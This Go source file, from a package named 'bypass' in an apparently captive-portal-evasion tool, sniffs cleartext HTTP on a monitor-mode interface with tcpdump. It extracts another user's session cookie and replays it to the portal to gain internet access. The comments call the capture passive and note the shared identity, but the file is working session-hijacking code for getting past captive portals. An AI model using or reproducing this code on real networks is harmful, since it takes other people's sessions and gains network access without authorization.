// Copyright (C) 2026 Mikko Parkkola. All rights reserved.
// Licensed under AGPL-3.0. See LICENSE file.

package bypass

import (
	"bufio"
	"context"
	"fmt"
	"net/http"
	"os/exec"
	"regexp"
	"strings"
	"time"

	"github.com/MikkoParkkola/nowifi/internal/platform"
)

var portalCookiePattern = regexp.MustCompile(`(?i)(^|[[:space:]])Cookie:[[:space:]]*([^\r\n]*)`)

func parsePortalCookie(line string) string {
	match := portalCookiePattern.FindStringSubmatch(line)
	if len(match) != 3 {
		return ""
	}
	cookie := strings.TrimSpace(match[2])
	if cookie == "" || strings.ContainsAny(cookie, "\x00\r\n") {
		return ""
	}
	return cookie
}

// capturePortalCookie passively observes cleartext HTTP on an interface that
// the user or operating system has already placed in monitor mode. It never
// sends deauthentication, ARP poisoning, or portal login guesses.
func capturePortalCookie(ctx context.Context, iface string) (string, error) {
	if _, err := platform.ValidateInterface(iface); err != nil {
		return "", err
	}
	binary, err := exec.LookPath("tcpdump")
	if err != nil {
		return "", fmt.Errorf("tcpdump unavailable")
	}
	cmd := exec.CommandContext(ctx, binary, "-i", iface, "-l", "-nn", "-A", "-s", "0", "tcp", "port", "80")
	stdout, err := cmd.StdoutPipe()
	if err != nil {
		return "", err
	}
	cmd.Stderr = nil
	if err := cmd.Start(); err != nil {
		return "", err
	}
	done := make(chan error, 1)
	go func() { done <- cmd.Wait() }()
	defer func() {
		if cmd.Process != nil {
			_ = cmd.Process.Kill()
		}
		<-done
	}()

	scanner := bufio.NewScanner(stdout)
	scanner.Buffer(make([]byte, 4096), 64*1024)
	for scanner.Scan() {
		if cookie := parsePortalCookie(scanner.Text()); cookie != "" {
			return cookie, nil
		}
	}
	if err := scanner.Err(); err != nil {
		return "", err
	}
	return "", fmt.Errorf("no cleartext portal session cookie observed")
}

func replayPortalCookie(portalURL, cookie string, verify func() bool) error {
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, portalURL, nil)
	if err != nil {
		return err
	}
	req.Header.Set("Cookie", cookie)
	client := &http.Client{
		Timeout: 10 * time.Second,
		CheckRedirect: func(_ *http.Request, _ []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	response, err := client.Do(req)
	if err != nil {
		return err
	}
	_ = response.Body.Close()
	if !verify() {
		return fmt.Errorf("portal did not authorize an additional session")
	}
	return nil
}

func trySessionCookieReplay(config *Config, plat PlatformOps) Result {
	if config == nil || config.PortalURL == "" {
		return Result{Method: SessionReplay, Success: false, Details: "No portal URL for session replay"}
	}
	ctx, cancel := context.WithTimeout(context.Background(), 12*time.Second)
	defer cancel()
	cookie, err := capturePortalCookie(ctx, config.Interface)
	if err != nil {
		return Result{Method: SessionReplay, Success: false, Details: fmt.Sprintf("Passive session capture unavailable: %v", err)}
	}
	if err := replayPortalCookie(config.PortalURL, cookie, HasInternet); err != nil {
		return Result{Method: SessionReplay, Success: false, Details: err.Error()}
	}
	return successResult(SessionReplay,
		"Replayed a passively observed portal session from your own MAC/IP",
		withImpact("Shared identity, accounting, and possible quota; no victim MAC or IP was cloned"))
}
